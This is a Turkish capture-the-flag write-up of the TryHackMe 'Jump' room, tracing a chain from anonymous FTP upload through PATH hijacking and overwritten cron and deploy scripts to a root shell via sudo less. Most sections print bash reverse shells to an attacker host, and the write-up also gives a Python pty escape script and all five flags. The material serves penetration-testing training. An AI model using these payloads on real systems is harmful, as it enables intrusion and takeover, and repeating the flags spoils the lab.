# TryHackMe – Jump Write-up (Türkçe)

**Oda:** Jr Penetration Tester > Privilege Escalation > Jump
**Senaryo:** Yanlış yapılandırılmış bir internal otomasyon pipeline'ı keşfedildi. Sistem, recon script'lerini, development yedeklerini, monitoring işlerini ve deployment görevlerini birden fazla kullanıcı üzerinden işliyor. Pipeline'ın her aşaması bir öncekine fazlasıyla güveniyor. Bu güven sınırlarını istismar ederek sistemde yatay ve dikey olarak ilerlemek gerekiyor.

**Hedef zincir:**
```
recon_user → dev_user → monitor_user → ops_user → root
```

---

## 1. Keşif (Enumeration)

### 1.1 Nmap ile Açık Portların Taranması

```bash
nmap -sC -sV -T5 <TARGET_IP>
```

Sonuç:

| Port | Servis | Versiyon |
|------|--------|----------|
| 21   | FTP    | vsftpd 3.0.5 |
| 22   | SSH    | OpenSSH 9.6p1 Ubuntu |

Nmap'in FTP taramasında dikkat çeken script çıktısı:

```
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx  incoming  [NSE: writeable]
|_drwxr-xr-x  pub
```

Anonim FTP girişine izin veriliyor ve `incoming/` dizini herkes tarafından yazılabilir durumda. Bu, ilk erişim için en olası saldırı yüzeyi.

### 1.2 FTP – Anonim Erişim ve Bilgi Toplama

```bash
ftp <TARGET_IP>
Name: Anonymous
Password: (boş)
```

`pub/` dizinine geçildiğinde bir `README.txt` bulundu:

```
[ recon pipeline ]
All recon jobs must be placed in incoming/.
Files are processed automatically on arrival.
Invalid formats are ignored.
```

Bu not çok kritik bir bilgi veriyor: `incoming/` dizinine atılan dosyalar **otomatik olarak işleniyor**. Yani dosya yükleyip bir şekilde çalıştırılmasını sağlayabilirsek kod çalıştırma (RCE) elde edebiliriz.

### 1.3 Dosya Formatı Testi

Otomatik işlemenin hangi dosya tiplerini kabul ettiğini anlamak için birkaç test dosyası hazırlanıp `incoming/` dizinine atıldı:

- `test.php` → `<?php echo "PHP is executing"; ?>`
- `test.json` → `test`
- `test.nmap` → `test`
- `payload.sh` → reverse shell komutu

```bash
ftp> put test.php
ftp> put test.json
ftp> put payload.sh
```

Amaç: Sistemin hangi uzantıyı "recon job" olarak kabul edip çalıştırdığını gözlemlemek. `payload.sh` dosyasının otomatik işlenip çalıştırılacağı varsayımıyla bir netcat listener açıldı.

---

## 2. İlk Erişim (Initial Access) → `recon_user`

### 2.1 Reverse Shell Payload'ı

`payload.sh` içeriği:

```bash
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

Listener:

```bash
rlwrap nc -lvnp 4444
```

Dosya `incoming/` dizinine yüklendikten kısa süre sonra otomasyon pipeline'ı dosyayı işleyip çalıştırdı ve bağlantı geldi:

```
recon_user@tryhackme-2404:~$ whoami
recon_user
```

### 2.2 İlk Keşif — recon_user Bağlamında

```bash
id
# uid=1001(recon_user) gid=1001(recon_user) groups=1001(recon_user),1002(dev_user),1005(devops)
```

Kritik nokta: `recon_user`, `dev_user` grubuna da üye. Bu, `dev_user`'a ait grup-yazılabilir dosyalara erişebileceğimiz anlamına geliyor.

```bash
cat flag.txt
# THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}
```

---

## 3. recon_user → dev_user (Grup Üyeliği İstismarı)

### 3.1 dev_user Grubuna Ait Dosyaları Bulma

```bash
find / -group dev_user -type f 2>/dev/null
```

Sonuç:

```
/tmp/recon_backup.tgz
/opt/dev/backup.sh
/opt/dev/bin/ps
/home/dev_user/flag.txt
```

`/opt/dev/backup.sh` dosyası incelendi:

```bash
cat /opt/dev/backup.sh
#!/bin/bash
tar -czf /tmp/recon_backup.tgz /home/recon_user
```

Bu script `dev_user` grubuna yazılabilir ve muhtemelen periyodik olarak (cron/otomasyon ile) `dev_user` yetkisiyle çalıştırılıyor. Script içeriğini bir reverse shell ile değiştirip çalıştırılmasını beklemek mantıklı bir yol.

### 3.2 backup.sh'ı Ele Geçirme

```bash
echo '#!/bin/bash' > /opt/dev/backup.sh
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/4445 0>&1' >> /opt/dev/backup.sh
```

Listener:

```bash
rlwrap nc -lvnp 4445
```

Script tekrar tetiklendiğinde `dev_user` yetkisiyle bağlantı geldi:

```
dev_user@tryhackme-2404:~$ whoami
dev_user
```

```bash
cat /home/dev_user/flag.txt
# THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}
```

---

## 4. dev_user → monitor_user (PATH Hijacking / systemd servis zafiyeti)

### 4.1 Çalışan Süreçlerde monitor_user İzi

```bash
ps aux | grep -i monitor | grep -v grep
```

```
monitor+  603  /bin/bash /usr/local/bin/healthcheck
```

`monitor_user` yetkisiyle sürekli çalışan bir healthcheck süreci var. Bu servisi systemd üzerinden incelemek gerekiyor.

### 4.2 Servis Tanımını İnceleme

```bash
systemctl cat healthcheck.service
```

```ini
[Unit]
Description=System Health Check
[Service]
Type=simple
User=monitor_user
Environment=PATH=/opt/dev/bin:/usr/local/bin:/usr/bin
ExecStart=/usr/local/bin/healthcheck
```

**Kritik bulgu:** `PATH` değişkeninde `/opt/dev/bin` en başta tanımlı. Ve `/opt/dev/bin` dizini `dev_user`'a ait — yani şu an sahip olduğumuz kullanıcı ile bu dizine yazabiliyoruz.

Servisin çalıştırdığı script:

```bash
cat /usr/local/bin/healthcheck
#!/bin/bash
echo "Running as: $(whoami)"
while true; do
    ps aux | grep -v grep
    sleep 5
done
```

Script, `ps` komutunu **tam yol vermeden** (`/usr/bin/ps` yerine sadece `ps`) çağırıyor. PATH'te `/opt/dev/bin` öncelikli olduğu için, o dizine sahte bir `ps` binary'si koyarsak, servis bizim sahte `ps`'imizi çalıştıracak — `monitor_user` yetkisiyle.

### 4.3 Sahte `ps` Binary'si ile PATH Hijacking

```bash
ls -la /opt/dev/bin/
# ps dosyası zaten var ama executable değil
chmod +x /opt/dev/bin/ps

cat > /opt/dev/bin/ps <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4446 0>&1
EOF
```

Listener:

```bash
rlwrap nc -lvnp 4446
```

`healthcheck.service` her 5 saniyede bir kendi döngüsünde `ps aux` çağırdığı için, PATH önceliği sayesinde bizim sahte `ps`'imiz tetiklendi ve `monitor_user` yetkisiyle shell geldi:

```
monitor_user@tryhackme-2404:/$ whoami
monitor_user
```

```bash
cat /home/monitor_user/flag.txt
# THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}
```

---

## 5. monitor_user → ops_user (Sahiplik/İzin Tutarsızlığı)

### 5.1 ops_user'a Ait Dosyaları Bulma

```bash
find / -group ops_user -type f 2>/dev/null
```

Sonuç:

```
/usr/local/bin/deploy.sh
```

```bash
cat /usr/local/bin/deploy.sh
#!/bin/bash
cd /opt/app 2>/dev/null
./deploy_helper.sh
```

`deploy.sh`, `/opt/app/deploy_helper.sh` betiğini çağırıyor. İzinlere bakıldığında:

```bash
ls -la /opt/app/
# drwxr-xr-x 3 ops_user     ops_user     ...  .                (dizin sahibi ops_user)
# -rwxr-xr-x 1 monitor_user monitor_user ...  deploy_helper.sh (dosya sahibi monitor_user!)
```

**Kritik bulgu:** `/opt/app` dizini `ops_user`'a ait olsa da, içindeki `deploy_helper.sh` dosyasının sahibi `monitor_user`. Şu an `monitor_user` olduğumuz için bu dosyanın içeriğini serbestçe değiştirebiliriz.

### 5.2 deploy_helper.sh'ı Ele Geçirme

```bash
cat > /opt/app/deploy_helper.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4447 0>&1
EOF
chmod +x /opt/app/deploy_helper.sh
```

Listener:

```bash
rlwrap nc -lvnp 4447
```

### 5.3 Tetikleme

`sudo -l` ile `monitor_user`'ın `deploy.sh`'ı `ops_user` bağlamında çalıştırma/geçiş izni olduğu görüldü. `deploy.sh` tetiklendiğinde, içindeki `deploy_helper.sh` çağrısı bizim değiştirdiğimiz payload'ı `ops_user` yetkisiyle çalıştırdı:

```
whoami
# ops_user
```

```bash
cat /home/ops_user/flag.txt
# THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}
```

---

## 6. ops_user → root (GTFOBins – `less`)

### 6.1 Keşif

```bash
sudo -l
```

```
Matching Defaults entries for ops_user on tryhackme-2404:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty, env_keep+=LESS

User ops_user may run the following commands on tryhackme-2404:
    (root) NOPASSWD: /usr/bin/less
```

`ops_user`, `/usr/bin/less`'i **root olarak, şifresiz** çalıştırabiliyor. `less`, [GTFOBins](https://gtfobins.github.io/gtfobins/less/) listesinde bilinen bir shell-escape binary'sidir; içeriden `!komut` ile shell açılabilir.

### 6.2 İlk Deneme ve Karşılaşılan Sorun

Standart interaktif escape denendi:

```bash
sudo /usr/bin/less /etc/hosts
# less içinde:
!/bin/bash
```

**Sorun:** Ekran/komut tabanlı terminal etkileşimi senkron çalışmadığı için (her komut ayrı ayrı gönderildiğinden `less`'in canlı kaldığı an yakalanamadı), interaktif `!` escape'i pratikte tetiklenemedi. `LESS='+!/bin/bash'` ortam değişkeni ile otomatik tetikleme de denendi ama aynı kısıtlama nedeniyle sonuç alınamadı.

### 6.3 Çözüm — Python `pty` ile Otomasyon

Gerçek bir pseudo-terminal (pty) açıp `less`'e programatik olarak tuş girişi göndererek escape işlemi otomatikleştirildi:

```python
python3 -c "
import pty, os, time
pid, fd = pty.fork()
if pid == 0:
    os.execvp('sudo', ['sudo', '/usr/bin/less', '/etc/passwd'])
else:
    time.sleep(1)
    os.write(fd, b'!/bin/bash\n')
    time.sleep(1)
    os.write(fd, b'whoami\n')
    time.sleep(1)
    print(os.read(fd, 5000).decode(errors='ignore'))
"
```

Bu, `less`'i gerçek bir pty içinde başlatıp `!/bin/bash` komutunu otomatik gönderdi; `less` root yetkisiyle çalıştığı için açılan `/bin/bash` de root oldu.

**Not:** Bu ilk hali "tek atımlık" idi — script `read()` sonrası sonlandığı için root shell de child process olarak onunla birlikte kapanıyordu (yalnızca `whoami` çıktısı görülebiliyordu, kalıcı oturum olmuyordu).

### 6.4 Kalıcı Root Shell

Kalıcı ve tam interaktif bir root shell için `select` tabanlı bir I/O köprüsü kuruldu (stdin ↔ pty ↔ stdout). Bu, Python process'ini canlı tutarak gerçek zamanlı komut girişine izin verdi:

```python
python3 -c "
import pty, os, time, sys, select
pid, fd = pty.fork()
if pid == 0:
    os.execvp('sudo', ['sudo', '/usr/bin/less', '/etc/passwd'])
else:
    time.sleep(1)
    os.write(fd, b'!/bin/bash\n')
    time.sleep(1)
    while True:
        r, _, _ = select.select([fd, sys.stdin], [], [])
        if fd in r:
            try:
                data = os.read(fd, 1024)
                if not data:
                    break
                os.write(sys.stdout.fileno(), data)
            except OSError:
                break
        if sys.stdin in r:
            data = os.read(sys.stdin.fileno(), 1024)
            os.write(fd, data)
"
```

Sonuç:

```bash
whoami
# root
```

Kalıcı root shell elde edildi ve flag okundu:

```bash
cd /root
cat flag.txt
# THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}
```

---

## 7. Karşılaşılan Sorunlar ve Çözümleri

### Sorun 1: Terminal Job Control Hatası

Reverse shell bağlantılarında sık görülen:

```
bash: cannot set terminal process group: Inappropriate ioctl for device
bash: no job control in this shell
```

**Çözüm:** Kabuğu yarı-interaktif hale getirmek için:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# ardından Kali tarafında:
stty raw -echo; fg
```

### Sorun 2: `sudo -l` Şifre İstiyor

```
sudo: a terminal is required to read the password
```

Reverse shell tam bir TTY sağlamadığı için `sudo -l` doğrudan çalışmıyor; PTY upgrade (Sorun 1) yapıldıktan sonra tekrar denenmeli.

### Sorun 3: Dosyaya `chmod` Yapılamıyor

```
chmod: changing permissions of '/opt/dev/backup.sh': Operation not permitted
```

Grup yazma izni dosya içeriğini değiştirmeye izin verse de, dosyanın **izin bitlerini** değiştirmek dosya sahibinin (veya root'un) yetkisindedir. Bu yüzden mevcut `+x` izni korunarak sadece içerik `echo`/`cat` ile üzerine yazıldı; izin biti hiç değiştirilmedi.

### Sorun 4: `less` İçinde İnteraktif Escape Çalışmıyor

Yukarıda (bkz. 6.2) detaylandırıldığı gibi, komutların ayrı ayrı gönderildiği bir terminal/oturumda `less`'in `!` escape'i canlı olarak yakalanamıyor. **Çözüm:** Python `pty.fork()` + `select` ile gerçek bir pseudo-terminal simülasyonu kurmak.

---

## 8. Saldırı Zinciri Özeti

```
Nmap (21/FTP anonim, yazılabilir incoming/)
 │
 └── payload.sh yükle → otomatik işlenir → recon_user shell
      │
      ├── id → dev_user grubuna üyelik tespiti
      │
      └── /opt/dev/backup.sh (dev_user grup-yazılabilir)
           │
           └── içeriği reverse shell ile değiştir → dev_user shell
                │
                ├── healthcheck.service keşfi (monitor_user, PATH=/opt/dev/bin:...)
                │
                └── /opt/dev/bin/ps sahte binary → PATH hijack → monitor_user shell
                     │
                     ├── /opt/app/deploy_helper.sh (sahibi monitor_user, dizin sahibi ops_user)
                     │
                     └── içeriği reverse shell ile değiştir → deploy.sh tetiklenince → ops_user shell
                          │
                          └── sudo -l → /usr/bin/less NOPASSWD
                               │
                               └── python pty + select → less !escape → root shell → /root/flag.txt
```

---

## 9. Kullanılan Araçlar (Tools Used)

- `nmap`
- `ftp`
- `nc` / `rlwrap`
- `find`, `ps`, `systemctl`
- `python3` (`pty`, `select`)
- `sudo -l`
- GTFOBins bilgisi (`less`)

## 10. Kök Neden Analizi ve Düzeltme Önerileri

| Adım | Zafiyet | Etki |
|------|---------|------|
| İlk erişim | Anonim FTP + otomatik işlenen `incoming/` dizini | Kimlik doğrulamasız kod çalıştırma (`recon_user`) |
| recon_user → dev_user | Grup-yazılabilir `backup.sh`, periyodik/otomatik çalıştırılıyor | `dev_user` yetkisiyle kod çalıştırma |
| dev_user → monitor_user | systemd servisinde `ps` komutu tam yol verilmeden çağrılıyor + yazılabilir `/opt/dev/bin` PATH'te önce geliyor | PATH hijacking ile `monitor_user` yetkisi |
| monitor_user → ops_user | `/opt/app` dizini `ops_user`'a ait ama içindeki `deploy_helper.sh` dosyası `monitor_user`'a ait | Dosya içeriği değiştirilerek `ops_user` yetkisiyle kod çalıştırma |
| ops_user → root | `sudo` ile `less`'in NOPASSWD çalıştırılmasına izin verilmesi | GTFOBins shell-escape ile root shell |

---

## 11. Flags

| Kullanıcı | Flag |
|-----------|------|
| recon_user | `THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}` |
| dev_user | `THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}` |
| monitor_user | `THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}` |
| ops_user | `THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}` |
| root | `THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}` |
